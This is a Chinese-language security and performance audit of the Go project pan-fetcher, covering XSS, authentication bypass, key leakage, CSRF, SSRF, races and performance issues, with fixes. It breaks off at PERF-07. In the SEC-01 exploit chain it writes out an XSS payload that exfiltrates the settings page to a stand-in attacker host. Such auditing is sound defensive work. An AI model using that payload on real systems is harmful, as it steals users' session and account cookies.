# pan-fetcher 安全与性能审计报告

- 审计日期：2027-01-01
- 代码版本：`7e4d2d7`（master，领先 origin/master 49 个提交）
- 范围：仓库全部生产代码（65 个 `.go` 文件，约 2.13 万行）以及 Dockerfile、docker-compose、安装脚本、发布工作流
- 方式：静态代码审计（路由/认证、输出编码、命令执行、外部请求、文件与密钥、并发、持久化、前端渲染）+ 工具验证（`go vet`、`go test`、`go test -race`、`govulncheck`）
- 本报告只记录问题与建议，未改动任何生产代码。

## 结论速览

| 编号 | 级别 | 类别 | 位置 | 摘要 |
| --- | --- | --- | --- | --- |
| SEC-01 | **严重** | XSS | `server/templates.go:2601`、`:2402`、`:2151`、`:2467` | 索引器标题/TMDB 标题直接拼进 `innerHTML`，可窃取会话与 115 Cookie |
| SEC-02 | **高** | 认证绕过 | `server/server.go:1134`、`:1798` | `/login/qrcode`、`/login/cookies` 未登录即可调用，可替换 115 账号会话 |
| SEC-03 | **高** | 认证绕过 / DoS | `server/server.go:1823`、`:1844` | `/rss/search` 未纳入认证，任何人可借用户 Jackett 搜索并放大扇出 |
| SEC-04 | **高** | 敏感信息泄露 | `jackett/client.go:487`、`server/indexer_health.go:244`、`server/server.go:1899` | 连接错误携带含 `apikey` 的完整 URL，经 502 响应、日志、运行问题泄露 |
| SEC-05 | 中 | 会话管理 | `server/server.go:5389`、`:1148`、`:5360` | Cookie 无 HttpOnly/Secure/SameSite，服务端会话永不过期，改密不吊销，登录无限速 |
| SEC-06 | 中 | 不安全默认 | `server/server.go:1129`、`:1384` | 默认无密码且监听 `0.0.0.0`，首次访问者可自行设置密码并接管 |
| SEC-07 | 中 | 配置失效 | `server/server.go:1210`、`:1384` | `domain` 绑定配置被接收但从未使用，始终监听全部网卡 |
| SEC-08 | 中 | 数据竞争 | `server/server.go:122`、`:2522`、`media/tmdb.go:334` | 多个全局/共享状态无锁读写，可致错误配置、空指针或流程异常 |
| SEC-09 | 中 | CSRF | `server/server.go:5688`、`:1800`、`:3601` | 状态变更接口无 CSRF 校验，`/subs/run` 等接受 GET；仅依赖浏览器默认 Lax |
| SEC-10 | 中 | 供应链 | `server/server.go:4032`、`jackett/install.go:194` | 自更新与 Jackett 安装只靠 GitHub HTTPS，无校验和/签名，解压无大小上限 |
| SEC-11 | 高 | 依赖漏洞 | `go.mod:20-21` | `govulncheck`：37 个可达漏洞（`x/net v0.20.0` 19 个 + 本机 Go 1.26.4 标准库 18 个） |
| SEC-12 | 中低 | SSRF | `server/server.go:3926`、`:5697` | 认证后可让服务端请求任意 URL（测试 Jackett、订阅运行、Webhook 测试） |
| SEC-13 | 低 | 密钥保护 | `server/server.go:822`、`config/toml.go:256` | web 密码明文写入、web-settings/config 以 0644 落盘 |
| SEC-14 | 低 | 其他 | `server/server.go:2358`、`:1959`、`rsssite/rsssite.go:80` | 手拼 JSON、XML 注入 `Host`、`regexp2.MustCompile` 崩溃/ReDoS、缺少安全响应头 |
| PERF-01 | 中高 | 高频写盘 | `server/indexer_health.go:91`、`server/issues.go:105` | 每次搜索按索引器数同步整文件重写健康与问题 JSON，且在锁内完成 |
| PERF-02 | 中高 | 无界并发/内存 | `server/indexer_health.go:226`、`jackett/client.go:381` | Jackett 扇出 goroutine 无上限，上游响应体 `ReadAll` 无上限 |
| PERF-03 | 中 | 无界缓存 | `media/tmdb.go:20`、`:220` | TMDB `sync.Map` 缓存只增不减 |
| PERF-04 | 中 | 前端主线程 | `server/templates.go:1512`、`:1546` | 每次排序/筛选/翻页都序列化全量结果进 sessionStorage 并整表重建 DOM |
| PERF-05 | 中低 | 连接/超时 | `server/server.go:1237`、`p115/httpclient.go:100` | 代理客户端每次新建 Transport；115 客户端无整体超时；按 host 客户端表无界 |
| PERF-06 | 中 | SQLite | `store/store.go:48` | 未启用 WAL/busy_timeout，与 README“SQLite（WAL）”不符，并发写易 `database is locked` |
| PERF-07 | 低中 | 持久化可靠性 | `server/server.go:592`、`server/issues.go:105` | 多个 JSON 文件直接覆盖写，非原子，崩溃可致截断/丢失 |
| PERF-08 | 低 | 遗留路径 | `p115/p115.go:271`、`subscribe/subscribe.go` | 遗留订阅路径按资源 N+1 查库/查 TMDB；每次抓取新建 gofeed Parser |

---

## 一、安全漏洞

### SEC-01（严重）搜索结果与 TMDB 卡片存在 DOM XSS，可接管面板与 115 账号

**位置**

- `server/templates.go:2601-2607` `buildRowHTML`：标题、页面链接、大小、日期、索引器名全部直接拼进 HTML 字符串。
- `server/templates.go:1546` 用 `tbody.innerHTML = rows.map(buildRowHTML)` 渲染；结果来自 `#search-payload` 的 `JSON.parse`（`:1401`、`:1685-1690`），内容原样保留。
- `server/templates.go:2402-2419`、`:2467-2475`（发现页热门卡片）、`:2151-2163`（搜索页 TMDB 卡片）同样直接拼接 `it.title`、`it.year`、`it.poster`。
- `server/templates.go:729-745` `showModal` 将 `body` 写入 `innerHTML`，而 `alertModal(j.msg)`、`alertModal(e.message)` 遍布页面（如 `:799`、`:2708`、`:2934`、`:3166`）。
- `server/templates.go:3121` 设置页把 115 全部 Cookie 放在 `value="{{.Cookies}}"`；`server/server.go:5901` 每个页面都会加载。
- `server/server.go:5389` 会话 Cookie 未设置 `HttpOnly`。

**问题**

```js
var title=item.page_url?'<a href="'+item.page_url+'" target="_blank">'+(item.title||'')+'</a>':(item.title||'');
...
return '<tr data-title="'+esc(item.title)+'">...<td>'+title+'</td>...<td>'+(item.indexer||'')+'</td>...';
```

`esc` 只转义 `&` 与 `"`，且标题是作为 HTML 正文插入的，`<`、`>` 完全未处理。标题、页面 URL、索引器名都来自公开 BT 索引站返回的 RSS/Torznab 数据（`jackett/client.go:546-549`），任何能在被索引站点发布种子的人都能控制标题。

**利用链**

1. 攻击者在用户会搜索的关键词（热门番剧名）下发布标题为
   `<img src=x onerror="fetch('/settings').then(r=>r.text()).then(t=>fetch('https://attacker/?'+btoa(t)))">` 的种子。
2. 用户在面板搜索该关键词，`buildRowHTML` 把它写入 `innerHTML`，脚本在面板同源执行。
3. 脚本读取 `/settings` 页面中回显的 115 Cookie（`templates.go:3121`）以及 `document.cookie` 中的 `r2c_session`，发送给攻击者；或直接调用 `/api/fs/*`、`/settings`、`/add` 等接口。
4. 结果：115 网盘账号与面板完全沦陷。该 XSS 同样可通过索引器错误信息（`j.msg` 来自 `err.Error()`）触发。

**建议**

- 所有动态行改用 DOM API（`textContent` / `setAttribute`）或统一使用能转义 `& < > " '` 的 `escHTML`；链接只允许 `http:`、`https:`、`magnet:` 并转义属性值。
- `alertModal` 等通用弹窗默认按纯文本处理（`textContent`），确需富文本时传已转义片段。
- 会话 Cookie 增加 `HttpOnly; Secure; SameSite=Lax`（HTTPS 时），并添加严格的 CSP（`default-src 'self'; script-src 'self' 'unsafe-inline'` 的 inline 脚本现状下至少限制 `connect-src`/`img-src` 并移除 `unsafe-eval` 需求）。
- 不要把 115 Cookie 回显到 HTML 中；设置页可改为「已登录」状态和重新登录入口。

### SEC-02（高）未认证即可调用 `/login/qrcode` 与 `/login/cookies`，可替换 115 会话

**位置**

- `server/server.go:1127-1145` `authCheck`，第 1134 行把 `/login`、`/login/qrcode`、`/login/cookies` 直接放行。
- `server/server.go:1798-1799` 两条路由仍包着 `authCheck`，因此即使设置了 web 密码也无需会话。
- `server/server.go:3859-3899` `handleQRLogin`：`POST` 启动 115 扫码登录；`?poll=1` 轮询，成功后 `s.SetAgent(newAgent)`。
- `server/server.go:3901-3924` `handleCookiesLogin`：`POST cookies=...`，`ReloginWithCookies` 成功后 `s.SetAgent(newAgent)`。

**问题与影响**

- 任何能访问面板端口的人都可在不知道 web 密码的情况下改变服务器持有的 115 登录态：用自己的 115 Cookie 覆盖，使面板后续订阅、文件操作执行在攻击者账号上；或把攻击者的扫码登录流程塞给管理员。
- `s.SetAgent`（`:118-123`）只做裸指针赋值，其他 goroutine 正在读 `s.Agent`，还引入数据竞争（见 SEC-08）。
- 这是面板认证边界上的直接绕过，不只是理论风险。

**建议**

- 从 `authCheck` 白名单移除这两个路径（登录页并不需要它们；`loginPage` 是独立 HTML）。
- 如确需首次登录 115，应在已通过 web 认证的设置页内调用，或为首次配置设计一次性的本地引导流程。
- `SetAgent` 加锁或通过原子指针/通道串行化，并在替换后清理页面缓存。

### SEC-03（高）`/rss/search` 未认证：认证绕过 + 搜索代理 + 扇出放大

**位置**

- `server/server.go:1823`：`mux.HandleFunc("/rss/search", s.handleRssSearch)`，没有 `authCheck`。
- `server/server.go:1844-1900`：查询 `q`、`indexers`、`sort`、`keyword` 后调用 `s.searchJackettSelected`，直接返回 Torznab RSS（含标题、磁力链接）。
- `server/server.go:1923-1930` 把 Jackett 结果写入响应。

**问题与影响**

- 设置了 web 密码后，未认证攻击者仍可：枚举并借用用户配置的全部 Jackett 索引器执行搜索、读取磁力/种子链接、读取索引器名称与错误详情。
- 每次请求可指定任意多个 `indexers`，触发等量的 Jackett 请求 goroutine 与健康状态整文件写盘（PERF-01/02），未认证即可造成 CPU、磁盘和上游配额消耗。
- 该端点是订阅调度器的内部数据源，本应只服务本机回环（`runSubscription` 对相对 URL 拼接 `http://127.0.0.1:<port>`，`:1559-1561`）。

**建议**

- 将 `/rss/search` 放入 `authCheck`，或单独校验「来自回环地址」或「携带订阅令牌」；对公网只暴露带签名/令牌的只读 feed。
- 加请求限速、限制 `indexers` 数量、并发信号量（见 PERF-02）。

### SEC-04（高）Jackett API Key 随错误信息泄露到未认证响应与日志

**位置**

- `jackett/client.go:454-492` 把 `apikey` 放进请求 URL（`:460`），传输错误以 `fmt.Errorf("jackett request: %w", err)` 返回（`:487`）；Go 的 `*url.Error` 文本包含完整 URL，因此含 `apikey`。
- 同样模式：`jackett/client.go:296-298`（`Test`）、`:370-372`（`fetchIndexers`）。
- `server/indexer_health.go:244`：`out.Errors[id] = fmt.Sprintf("%s: %v", id, r.err)`。
- `server/server.go:1898-1900`：全部失败时把错误拼入 502 响应正文（未认证可达）。
- `server/server.go:1891-1893`、`:4733`：错误写入运行日志；`server/indexer_health.go:148-152` 写入 `indexer-health.json` 与 `issues.json`，随后显示在面板和 `/api/logs`，开启 `notify_log` 时日志还会被推送到企业微信。

**利用与影响**

当 Jackett 不可达、超时或返回非 200 时（例如攻击者让某个指定索引器超时，或 Jackett 恰好离线），`/rss/search?q=x&indexers=<id>` 的 502 正文形如
`jackett search failed: <id>: jackett request: Get "http://.../torznab/api?apikey=<真实密钥>&...": context deadline exceeded`。
未认证即可获得 Jackett API Key，进而直接访问 Jackett 管理/搜索接口；日志中的密钥也会流入日志查看者与日志 Webhook。

**建议**

- 对错误文本统一脱敏：在 `jackett` 包内包装错误，剥离/替换 URL 查询参数中的 `apikey`、密码、token 后再返回；日志与 `LastError` 同样过滤。
- 不要把上游 `err.Error()` 原样返回给客户端（尤其未认证端点），改为通用错误码 + 关联 ID。
- 已泄露风险环境应轮换 Jackett API Key。

### SEC-11（高）依赖与工具链存在大量可达漏洞

`govulncheck -mode source ./...`（目标 `GOOS=linux`，扫描工具链 go1.26.4）报告 **37 个可达漏洞**：

- **Golang `golang.org/x/net v0.20.0`：19 个可达告警**（`go.mod:20`，间接依赖）。其中 11 个是 HTML 解析器的非线性/无限循环、命名空间处理与属性合并问题（GO-2024-3333、GO-2025-3595、GO-2026-4440/4441、GO-2026-5025、GO-2026-5027~5030、GO-2026-6860/6866），调用链为 `rsssite.GetFeed`（`rsssite/rsssite.go:55-60`）→ `gofeed.ParseString` → `x/net/html.Parse`，输入是订阅源返回的不可信 RSS/HTML；另有 IDNA 与 HTTP/2 流量控制、HPACK、ReverseProxy 等 DoS 类告警（GO-2026-5026/6603/6610/6611/6612/6617/7051/7052）。升级到 ≥ `v0.64.0`（当前最新 `v0.65.0`）可覆盖这些修复。
- **Go 标准库 18 个可达告警**（本机 go1.26.4）：`crypto/tls`、`encoding/xml`、`encoding/asn1`、`net/http`、`html/template`、`net/url`、`net/textproto`、`crypto/x509` 等（GO-2026-5856/5972/6088~6091/6218/6599/6600/6605/6607/6608/6613/6809/6859/7037/7039/7049）。其中多条 `net/http`、`encoding/xml`（解析 Jackett Torznab XML）、`html/template` 与本项目调用路径直接相关。
- 发布工作流 `.github/workflows/release.yml:193-195` 使用 `go-version: '1.25'` 浮动版本构建，二进制实际标准库版本随构建日变化；本次扫描用的是 go1.26.4，因此标准库项需以实际发布所用版本重新 `govulncheck` 确认，并固定到已修复补丁版本。
- 其他依赖也明显滞后：`gofeed v1.2.1`（最新 v1.7.0）、`go-sqlite3 v1.14.21`（最新 v1.14.55）、`goquery v1.8.1`、`x/text v0.14.0`。`govulncheck` 还提示 4 个“导入但当前未被调用”的包级漏洞与 5 个模块级漏洞（含 sqlite3 的 CVE），虽未计入可达数，仍建议随升级消除。

**建议**

1. `go get golang.org/x/net@v0.65.0 golang.org/x/text@latest` 并 `go mod tidy`，重新运行 `govulncheck ./...`。
2. CI 固定到当前受支持的最新 Go 补丁版本重建并发布，定期运行 `govulncheck`。
3. 对 RSS/Torznab 响应设置体积上限并优先升级解析器；这是无需改业务代码的高收益修复。

### SEC-05（中）会话与登录机制薄弱

**位置与问题**

- `server/server.go:5389`：`http.SetCookie(... {Name:"r2c_session", Value:token, Path:"/", MaxAge: 7天})`，缺少 `HttpOnly`、`Secure`、`SameSite`；脚本可读（放大 SEC-01）。
- `server/server.go:1092`、`:1148-1152`：`webSessions map[string]bool` 只在登录时写入、登出时删除；`validSession` 不检查有效期，无清理；Cookie 过期后服务端条目仍永久占用内存；密码修改（`:2520-2530`）不吊销既有会话，也没清理机制。
- `server/server.go:5384`：`pw == webPassword` 非常量时间比较；`:5371-5408` 登录接口无失败计数、无退避/锁定/验证码，无最小密码长度校验（模板 `:3654` 无 `minlength`，服务端裁剪空白与控制字符后可为 1 个字符）。
- `server/server.go:5360-5369`：登出是无 CSRF 防护的 GET，可被跨站强制登出。
- `server/server.go:1129-1131` 在 `webPassword == ""` 时直接放行所有路由，没有「首次使用必须设置密码」的门槛。

**建议**：会话存储记录 `expiresAt` 并定期清理；`SetPassword`/修改密码时清空会话；Cookie 加 `HttpOnly; Secure; SameSite=Lax`；登录失败按 IP/全局指数退避；密码用 bcrypt/argon2id/scrypt 哈希后保存；强制最小长度（≥10）；登出改为 POST 或仅用于状态清理。

### SEC-06（中）默认配置暴露：无密码 + 监听 0.0.0.0

- `server/server.go:1129-1131` 空密码放行；`:1384` 监听 `:端口`（全部网卡）。
- `Dockerfile` 未设置非 root 用户，`docker-compose.yml` 将 `8115:8115` 发布到宿主所有网卡，且 Jackett 的 `9117` 也直接暴露。配置示例与安装路径都不强制设置密码。
- 新装实例在没有设置密码前，任何网络访问者都可进入设置页设置 `web_password`（`handleSettings` 会直接写入全局 `webPassword`），并调用 Jackett 安装、自更新、执行包管理器命令（需要 root）等能力。

**建议**：默认只绑定 `127.0.0.1`（或 Docker 映射 `127.0.0.1:8115:8115`）；首次启动强制生成/要求密码；未设密码时在日志和页面给出显著警告；容器使用非 root 用户。

### SEC-07（中）`domain` 绑定配置被静默忽略

- `config/config.go:170-174`、`config/toml.go:262-290` 读取/保存 `[server] domain`；`cmd/rss2cloud.go:99` 调用 `srv.SetDomain(...)`；`server/server.go:1210-1213` 仅赋值 `s.Domain`。
- `server/server.go:1384` `Start` 写死 `addr := fmt.Sprintf(":%d", s.Port)`，全仓库再无 `s.Domain` 读取点。
- 影响：运维者按 README（`:249`）或 `--domain 127.0.0.1` 期望仅本机可访问时，实际仍暴露在全部网卡，属安全配置失效。

**建议**：`addr := net.JoinHostPort(s.Domain, strconv.Itoa(s.Port))`（空则 `:port`），并补充测试。

### SEC-08（中）共享状态数据竞争

| 状态 | 写 | 读 | 后果 |
| --- | --- | --- | --- |
| `webPassword` | `handleSettings` `server.go:2522`、`SetPassword` `:1098` | `authCheck` `:1129`、`handleLogin` `:5384`、`pageData` 等 | string 头撕裂、绕过或误拒登录 |
| `s.Agent` | `SetAgent` `:118-123`（可被未认证 SEC-02 触发） | 几乎所有 handler 与 `pageData` | 指针竞争、nil 解引用、请求间状态错乱 |
| `media.DefaultTMDB` / `tmdbProxyURL` | `InitTMDB` `media/tmdb.go:334`、`SetTMDBProxy` `:182-186`（设置保存时） | `server.go:2953/2993/3146` 及 `:3056/3065` 的 goroutine | 设置保存并发时读取到半初始化/旧 client，可 nil 崩溃 |
| `jackett.client.Transport` | `jackett.SetProxy` `jackett/client.go:62-68` | 所有 `client.Do` 搜索 | `http.Client` 字段并发写读（此前修过 `Jar`，同型问题仍在） |
| `connCheckTime/connCheckLoggedIn` | `pageDataWithCache` `server.go:5892-5898` | 并发页面请求同处 | 竞态，可能重复触发 115 连通性检查 |
| `taskCountCache/taskCountCacheAt` | `:1414`、`:2898` | `:2077`、`:2114` | 页面展示的计数错乱，竞态 |

**验证**：在 `media` 包加入临时探针（并发 `InitTMDB` 与读取 `DefaultTMDB`）运行 `go test -race ./media -run TestAuditDefaultTMDBRace`，立即报告 `WARNING: DATA RACE`（`media/tmdb.go:334` 写 vs 读，`NewTMDBClient` 内部字段读写）；探针已删除，工作区无残留。

**建议**：`webPassword` 用 `atomic.Value`/RWMutex；`s.Agent` 用互斥或不可变快照；`media` 提供带锁的 `GetTMDB()`/重建接口；`jackett.SetProxy` 在初始化时配置或对 client 加锁替换副本；用 `sync/atomic`/锁保护统计字段。在 Linux CI 中运行 `go test -race ./...` 作为门禁。

### SEC-09（中）缺少 CSRF 防护，部分状态变更接口接受 GET

- 所有 POST 处理器（`/settings` `:2467`、`/add` `:2120`、`/api/fs/*` `:2362` 起、`/settings/update` `:4032`、`/indexers/jackett/install` `:4812`、`/indexers/jackett/install-deps` `:4987`、`/api/webhooks` `:3601`、`/subs/*`、`/dedup/*` 等）都没有 CSRF token、Origin/Referer 校验；只依赖浏览器对未设置 SameSite 的 Cookie 默认按 Lax 处理（老浏览器/SameSite=None 兼容策略下更弱）。
- `POST /subs/run` 之外，`handleSubsRun`（`:5688-5727`）不校验方法，GET 会解析查询参数并触发 `runSubscription`（服务端抓取 `rss_url`、写入离线任务）。
- `/logout`（`:1800`）、`/settings/check-update`（`:3976`，触发外网请求）、`/indexers/jackett/env`（`:4973`，执行探测命令）、`/indexers/jackett/check-update`（`:5056`，外网请求）均接受 GET。
- 结合 SEC-06（默认无密码），CSRF/直接访问的门槛进一步降低。

**建议**：对状态变更接口强制校验方法；增加双提交 Cookie 或同步器 CSRF token，校验 `Origin` 与 `Sec-Fetch-Site`；Cookie 显式 `SameSite=Lax`（或严格）；GET 仅用于只读页面。

### SEC-10（中）自更新与 Jackett 安装缺少完整性校验

- `server/server.go:4032-4121` `handleDoUpdate`：从 GitHub `/releases/latest` 取 `browser_download_url`，按 `strings.Contains(a.Name, pattern)` 选资产（`:4071-4078`），`extractFromTarGz` 取任意 basename 等于 `pan-fetcher` 的文件（`:4137-4157`），直接写 `<exe>.new` 并 `rename` 为当前可执行文件（`:4105-4117`）；不校验 checksum、签名、文件类型或大小。下载响应状态码未检查（`:4085-4093`），`io.ReadAll(tr)` 无上限（解压炸弹可耗尽内存）。
- `jackett/install.go:194-258` 下载并解压 Jackett 归档，同样没有校验和/签名；解压路径有 `safeJoin` 防穿越（`:391-485`，这点做得好），但 `io.Copy(tmp, resp.Body)` 与解压总量无上限。`jackett/update.go:153-160` 复用该路径。
- `.github/workflows/release.yml` 未生成/上传 checksum 资产（仅上传二进制）。

**影响**：若 GitHub 账号/仓库、发布流程、TLS 终端或代理被攻破，攻击者可向所有「一键更新」用户投递任意可执行文件；这是高危供应链面。也缺少对仓库被误改/资产命名冲突的兜底。

**建议**：发布流程生成 `checksums.txt` 并用独立密钥签名（minisign/cosign）；更新端校验签名与 SHA-256、精确匹配资产名、检查响应 2xx、限制归档与解压体积上限（如 256 MB）；Jackett 安装同样校验。至少启用 GitHub artifact attestations 或固定摘要。

### SEC-12（中低）认证后的 SSRF / 任意 URL 抓取

- `server/server.go:3926-3938` `/settings/test-jackett`：`url` 来自表单，直接 `jackett.Test` → 服务端 GET 该 URL（`:286-323`）。
- `server/server.go:5688-5726` `/subs/run`：`rss_url` 任意，`runSubscription` → `ProcessRSSFeed` → `request.Get`（`rsssite/rsssite.go:55`）；`handleRSSFeed`（`:2172` 起）/订阅添加也保存任意 URL。经 SEC-09 的 GET 方式可被 CSRF 利用。
- `server/server.go:3601` 起 `/api/webhooks` 可保存/测试任意 URL（`notify/webhook.go:180-211`）；`proxy_http`、`jackett_url` 同理（代理地址可指向内网）。
- 这些接口都需要 web 会话，但管理员未必意识到服务端会访问任意地址；可探测/访问内网管理面、云元数据 `169.254.169.254`、本地文件服务等。

**建议**：仅允许 `http/https`，解析后拒绝回环/私网/链路本地/组播地址（按使用场景决定是否允许本机 Jackett），限制重定向，设置严格超时与响应大小上限；对高风险功能（Jackett URL、代理）给出明确确认与说明。

### SEC-13（低）密钥保护与文件权限

- `server/server.go:822-825` `saveWebSettings` 以 `os.WriteFile(path, data, 0644)` 写入 `web-settings.json`：其中含明文 `web_password`、`jackett_apikey`、`jackett_admin_password`、`tmdb_apikey`。已有文件的权限不会被 `WriteFile` 修正；默认 umask 022 下新文件为 0644，同机其他用户可读。
- `config/toml.go:256/286/316` 以 0644 重写 `config.toml`，可能含带凭据的代理 URL、旧版企业微信 Webhook 密钥。
- 做得好的部分：`p115` 的 `.cookies` 为 0600（`p115/p115.go:1027`），`webhooks.json` 走临时文件 + 0600 + rename（`notify/router.go:182-195`）。
- 建议：敏感设置统一 0600，目录 0700；Web 密码改为慢哈希；日志不打印掩码以外的密钥。

### SEC-14（低）其他健壮性与小问题

- **手拼 JSON**：`server/server.go:2352-2360` `writeFSResult` 用 `fmt.Fprintf` 把 `msg` 插入 JSON 字符串，115 返回的错误含引号/反斜杠时生成非法 JSON；前端又用 `alertModal(r.message)` 直接写入 `innerHTML`，与 SEC-01 同源放大。改用 `json.NewEncoder` 或 `writeJSON`。
- **XML 注入**：`/rss/search` 的频道 `<link>http://%s/search</link>` 直接使用 `r.Host`（`server/server.go:1959`），恶意 Host 头可破坏 feed XML。用 `xmlEscape` 并对 Host 做白名单校验。
- **`regexp2` 崩溃/ReDoS**：`rsssite/rsssite.go:79-87` 对 `config.Filter` 以 `/.../` 形式时调用 `regexp2.MustCompile`（无 `MatchTimeout`，非法表达式直接 panic）。该路径仅由 CLI `rss2cloud` 的 `AddRssUrlTask`/`ExecuteAllRssTask`（`p115/p115.go:234/341`）到达，非 Web 路径；但一个恶意/错误的过滤表达式可让进程崩溃或长时间占用 CPU。建议改用 `regexp.Compile` 并处理错误、或为 `regexp2` 设置超时。
- **安全响应头缺失**：未设置 `Content-Security-Policy`、`X-Content-Type-Options: nosniff`、`X-Frame-Options`/`frame-ancestors`、HTTPS 下 `Strict-Transport-Security`；页面可被第三方 iframe 嵌入并进行点击劫持。
- **登录口令处理**：`sanitizePassword`（`:5410-5425`）截断到 128 字节且按字符裁剪可能切断多字节字符；非阻塞问题，但应改用 `utf8.RuneCount` 校验而非字节截断。
- **`/api/webhooks` GET 返回明文 `secret`**（`notify.WebhookConfig.Secret` JSON 序列化）；这是编辑流程需要，但在 SEC-01 XSS 下可直接外带，建议仅返回掩码、更新时保留旧值。

---

## 二、性能与可靠性缺陷

### PERF-01（中高）搜索热路径：按索引器同步整文件重写健康/问题 JSON

- `server/indexer_health.go:91-117` `Record` 在持有 `st.mu` 时调用 `saveLocked`（`:73-88`）：`json.MarshalIndent` 整个 `items` 列表并 `os.WriteFile(indexer-health.json)`。
- `server/indexer_health.go:146-153` `recordIndexerOutcome` 每次失败还调用 `runtimeIssues.Raise`；`server/issues.go:114-135` 每次 `Raise`（即使条目已存在）都在 `st.mu` 内 `MarshalIndent` + `WriteFile(issues.json)`；成功时 `Resolve` 若无条目则无写。
- 一次带 N 个索引器的搜索在 `searchJackettSelected` 的收集循环（`:240-250`）里**同步串行**执行 N 次 `recordIndexerOutcome`：N 次健康文件全量重写 + F 次问题文件全量重写；期间持锁会阻塞 `/indexers`、仪表盘等读者。N=30 时每次搜索至少 30 次全量 JSON 编码与文件写，磁盘慢时直接拉长搜索响应尾延迟。文件随历史索引器数量增长而线性变大。
- 旧 `docs/performance-review.md` §3.1 已记录此问题，当前代码尚未处理。

**建议**：内存更新 + 去抖批量落盘（如 500ms–1s，退出时 flush），或搜索结束统一 `Save` 一次；写入移出互斥锁（锁内拷贝快照）；临时文件 + rename 原子替换；`Raise` 仅在内容/状态变化时标脏。

### PERF-02（中高）Jackett 扇出无并发上限，响应体读取无上限

- `server/indexer_health.go:226-233`：对每个选中的索引器 `go func(id)` 立即发起请求；无信号量/worker 池。激活较多索引器或大量订阅时，搜索/订阅轮询会瞬时向 Jackett 发出 N 个并发请求（每个最长 60s），并与 `jackett/client.go:34-40` 的连接池（`MaxIdleConnsPerHost=32`）交互放大。
- 该扇出可由 **未认证** `/rss/search?indexers=a,b,c,...`（SEC-03）任意触发，是低成本 DoS：每次请求创建 N 个 goroutine、N 个上游请求、N 次整文件写；同时 `/rss/search` 自身没有请求体/查询长度限制。
- 无界响应体：`jackett/client.go:381`、`:495` 对索引器列表/搜索结果 `io.ReadAll(resp.Body)` 后才 `xml.Unmarshal`；`request/request.go:162/191/209`、`rsssite/torrent.go:186` 亦同。被攻陷/恶意的索引器或种子站可返回超大响应或 gzip 炸弹（`request.GetByte` 会解压），导致内存峰值/OOM。

**建议**：为扇出加固定并发上限（如 6–8 个槽位的带缓冲信号量，并尊重请求上下文取消）；对 `/rss/search` 限流并限制 `indexers` 数量/长度；所有外部响应使用 `http.MaxBytesReader`/`io.LimitReader`（如 RSS 8 MB、Torznab 16 MB、.torrent 4 MB）并在超限时报错；HTTP 客户端设置 `ResponseHeaderTimeout` 与整体超时。

### PERF-03（中）TMDB 缓存无界且保存瞬时配置会丢弃缓存

- `media/tmdb.go:20` `cache sync.Map`，`:196` 读、`:220` 写，键为 `mediaType:query`；无 TTL、无容量上限。长期运行时每个不同搜索词/订阅标题都会永久保留（每条还带 `Seasons`/`Genres`），属于缓慢内存泄漏。
- `InitTMDB`（`:328-335`）与 `SetTMDBProxy`（`:181-187`）每次都重建 `DefaultTMDB`，不仅无锁（SEC-08），也使整个缓存瞬间失效；设置页每次保存 TMDB key/代理都会触发。

**建议**：使用带 TTL 的 LRU（如 1 万条/1 小时），或定期清理；proxy 变更时保留已缓存结果或按需重建；对 `DefaultTMDB` 访问加锁/原子指针。

### PERF-04（中）前端每次重新渲染都全量序列化并重建表格

- `server/templates.go:1512-1524` `saveSearchState()` 每次 `renderSearchView` 末尾（`:1557`）都会 `JSON.stringify` 完整 `searchAll/allTags/allGroups` 并同步写 `sessionStorage`；翻页、排序、筛选、每次关键词输入都会触发。
- `:1546` 每页都 `rows.map(buildRowHTML).join('')` 重建整个 `<tbody>`，丢失既有 DOM 与焦点（勾选状态靠重算）；`:1552` 还重建分面 chip 条。
- 结果上千条时（`SearchLimit=100` × 多索引器），主线程出现可感知卡顿，且 sessionStorage 有配额限制（超限被 catch 吞掉后状态丢失）。

**建议**：仅在数据变化/离开页面时保存状态，或 200–300ms 防抖；用 `DocumentFragment` 增量替换；对 `searchAll` 的 `JSON.stringify` 做缓存（dirty flag）；勾选状态用稳定 ID 保存而不是重建 DOM。

### PERF-05（中低）HTTP 客户端复用与超时不一致

- `server/server.go:1237-1248`：配置了 `ProxyHTTP` 时，**每次调用** `s.httpClient()` 都新建 `http.Transport` 与 `http.Client`。`handleDoUpdate` 一次更新调用两次（`:4046`、`:4085`），`handleCheckUpdate`（`:4003`）等亦然；每次新建意味着 TLS/TCP 重新握手，旧 Transport 的空闲连接要到 GC/finalizer 才释放，无连接复用。
- `p115/httpclient.go:89-101`：`newTransportClient` 只设 `ResponseHeaderTimeout=30s`、拨号/TLS 超时，`http.Client` 没有整体 `Timeout`，SDK 若在响应体读取阶段阻塞会无限挂起。
- `request/request.go:17-23`：`clientMap` 按 host 永久增长，每个 host 的 Transport 无 `IdleConnTimeout`（零值=不回收空闲连接），长跑进程会累积连接与内存；`MaxIdleConnsPerHost` 保持默认 2，突发下载容易反复建连。
- `rsssite/rsssite.go:60`：每次 `GetFeed` 都 `gofeed.NewParser()`，可复用包级 Parser（注意并发安全，可每 goroutine/加池）。
- `request/request.go:148-160` 手动处理 gzip/deflate，但下发 `DisableCompression: true` 且没有限制解压后大小（见 PERF-02）。

**建议**：缓存一个按代理 URL 键控的共享 `http.Client`（或初始化时一次性构建）；给 115 客户端加整体超时或 `context`；为 `clientMap` 设上限/空闲回收；复用 parser。

### PERF-06（中）SQLite 未启用 WAL / busy_timeout，README 描述不符

- `store/store.go:48` 仅 `sql.Open("sqlite3", path)`；全仓库没有 `PRAGMA journal_mode=WAL`、`busy_timeout`、`SetMaxOpenConns(1)` 或 `synchronous=NORMAL`。（`grep` 仅测试里出现 `sql.Open`，无任何 PRAGMA。）
- README `:261` 声称「SQLite（WAL）」，实际默认是 rollback journal + 无 busy 超时：并发写入（订阅调度器、HTTP handler、保存任务）会报 `database is locked`；每次提交的 fsync 开销也更高。
- `HasMagnetByXt`（`:134-144`）用 `LIKE '%xt%'` 且 `magnet` 列无索引，随历史行数线性扫描；`SaveMagnetItems`（`:99-125`）已事务化是好的，但 `HasItem` 对每条结果单独查询仍是 N+1（主要在遗留 CLI 路径）。

**建议**：在 DSN 中加 `?_journal_mode=WAL&_busy_timeout=5000&_synchronous=NORMAL`（go-sqlite3）并限制最大连接数/使用单写连接；为 `magnet` 建索引或存规范化 infohash 列并唯一索引；补一张符合实际行为的说明。

### PERF-07（低中）JSON 持久化非原子、全量重写

